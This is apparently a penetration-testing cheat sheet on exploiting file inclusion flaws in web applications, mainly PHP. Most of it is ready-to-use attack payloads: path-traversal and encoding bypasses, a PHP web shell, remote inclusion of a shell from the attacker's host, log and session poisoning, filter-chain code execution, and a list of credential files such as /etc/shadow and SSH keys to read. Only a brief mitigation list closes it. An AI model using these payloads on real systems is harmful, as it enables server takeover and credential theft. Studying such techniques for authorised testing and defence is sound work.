### What is It:
A server side vulnerability where an application passes user input directly into a file loading/inclusion function without validation or sanitization. This vulnerability allows attackers to load or execute files directly on the backend server.
### How to Find It
You can find file inclusion vulnerabilities by testing common parameters that load or refer to other files including `file=`, `page=`, `template=`, etc.
### How to Exploit it:
You can use it to read or execute files on the backend server. Occasionally payloads will have to be encoded so it's important to know how to bypass basic security filters. 
#### Commands:

| Value                                                                                                                                                                                                                           | Description                   |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------- |
| `/path/to/file`                                                                                                                                                                                                                 | Direct Reference              |
| `../../../path/to/file`                                                                                                                                                                                                         | Path Traversal                |
| `...//....//....//path/to/file`                                                                                                                                                                                                 | Non-recursive Path Traversal  |
| `%2E%2E%2F%2E%2E%2F%2E%2E%2Fpath%2Fto%2Ffile`                                                                                                                                                                                   | URL Encoding                  |
| `./current_directory/../../../path/to/file`                                                                                                                                                                                     | Approved Paths                |
| `php://filter/read=convert.base64-encode/resource=FILENAME`                                                                                                                                                                     | PHP Source Code Disclosure    |
| `php://filter/read=convert.base64-encode/resource=../../../../etc/php/7.4/apache2/php.ini` --> Check for `allow_url_include = On` --> `data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8%2BCg%3D%3D&cmd=COMMAND` | RCE with `allow_url_incluide` |
| `expect://COMMAND`                                                                                                                                                                                                              | RCE with `expect://`          |
| `php://input&cmd=COMMAND` in POST request with body `<?php system($_GET["cmd"]); ?>`                                                                                                                                            | RCE with `php://input`        |
| `sudo python -m pyftpdlib -p 21` --> `ftp://<OUR_IP>/shell.php&cmd=COMMAND`                                                                                                                                                     | RCE with FTP                  |
| `impacket-smbserver -smb2support share $(pwd)` --> `\\<OUR_IP>\share\shell.php&cmd=COMMAND`                                                                                                                                     | RCE with SMB                  |
| `echo 'GIF8<?php system($_GET["cmd"]); ?>' > shell.gif` --> Upload `shell.gif` --> `./upload_directory/shell.gif&cmd=COMMAND`                                                                                                   | RCE with Image Uploads        |
| `echo '<?php system($_GET["cmd"]); ?>' > shell.php && zip shell.jpg shell.php` --> upload `shell.zip` --> `zip://./upload_directory/shell.jpg%23shell.php&cmd=COMMAND`                                                          | RCE with ZIP archives         |
|                                                                                                                                                                                                                                 |                               |

#### RCE with HTTP RFI
1. Create a `shell.php` file with the below contents:
```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
```
2. Start a python HTTP server on port 80
3. Refer to the remote file in your request
```HTTP
http://<OUR_IP>:<LISTENING_PORT>/shell.php&cmd=COMMAND
```

#### RCE with Phar Script
1. Create a `shell.php` file with the below contents
```php
<?php
$phar = new Phar('shell.phar');
$phar->startBuffering();
$phar->addFromString('shell.txt', '<?php system($_GET["cmd"]); ?>');
$phar->setStub('<?php __HALT_COMPILER(); ?>');

$phar->stopBuffering();
```
2. Run the below bash command to rename it to a `jpg` file and set the file to read only
```bash
php --define phar.readonly=0 shell.php && mv shell.phar shell.jpg
```
3. Upload the `shell.jpg` file
4. Go to `phar://./upload_directory/shell.jpg%2Fshell.txt&cmd=COMMAND`

#### RCE with Apache2 Log Poisoning
1. Verify you can read the default log
```HTTP
../../../../var/log/apache2/access.log
```
2. Poison the log setting the `User-Agent` HTTP header to a PHP payload:
```HTTP
User-Agent: <?php system($_GET["cmd"]); ?>
```
3. Send a poisoned request with the custom `User-Agent` and file inclusion request:
```HTTP
../../../../var/log/apache2/access.log&cmd=COMMAND
```

#### RCE with PHP Session Poisoning
1. Verify you can read the session file in the form of `sess_PHPSESSIDNumber`
```HTTP
../../../../var/lib/php/sessions/sess_PHPSESSIDNumber
```
2. Poison the session log using a PHP payload in a file inclusion request:
```HTTP
%3C%3Fphp%20system%28%24_GET%5B%22cmd%22%5D%29%3B%3F%3E
```
3. Send a new file inclusion request to trigger the poisoning:
```HTTP
../../../../var/lib/php/sessions/sess_PHPSESSIONIDNumber&cmd=COMMAND
```

#### Common Target Files
When you confirm an LFI but don't yet have an RCE path, read these first for credentials, configuration, and recon.

| OS      | Files                                                                                                               |
| ------- | ------------------------------------------------------------------------------------------------------------------- |
| Linux   | `/etc/passwd`, `/etc/shadow`, `/etc/hosts`, `/proc/self/environ`, `/proc/self/cmdline`, `~/.ssh/id_rsa`, `/var/www/html/config.php`, `/etc/apache2/apache2.conf` |
| Windows | `C:\Windows\System32\drivers\etc\hosts`, `C:\Windows\win.ini`, `C:\inetpub\wwwroot\web.config`, `C:\xampp\apache\conf\httpd.conf` |

#### Fileless RCE via PHP Filter Chains
When you have an LFI into a PHP `include`/`require` but no file upload, no poisonable log or session, and `allow_url_include=Off`, you can still get RCE by chaining `convert.iconv` filters to make `php://filter` emit arbitrary PHP from nothing. Generate the chain with the synacktiv tool, then feed it to the vulnerable parameter.
```bash
# 1. Generate the chain (produces a long php://filter/... string)
python3 php_filter_chain_generator.py --chain '<?php system($_GET["cmd"]); ?>'
# 2. Send it to the vulnerable include parameter
curl 'http://TARGET/index.php?page=php://filter/CHAIN/resource=php://temp&cmd=id'
```

### How to Prevent It:
There are several ways to mitigate file inclusion vulnerabilities:
1. Avoid passing user input directly into file inclusion functions
2. Disable unnecessary or dangerous functions that execute commands directly in the server
3. Implement a strict whitelist of allowed inputs if file inclusion functions can't be directly disabled
4. Prevent path traversal by utilizing functionality within the programming language to ignore path characters and return on the file base name
5. Implement a web application firewall (WAF) to block common file inclusion payloads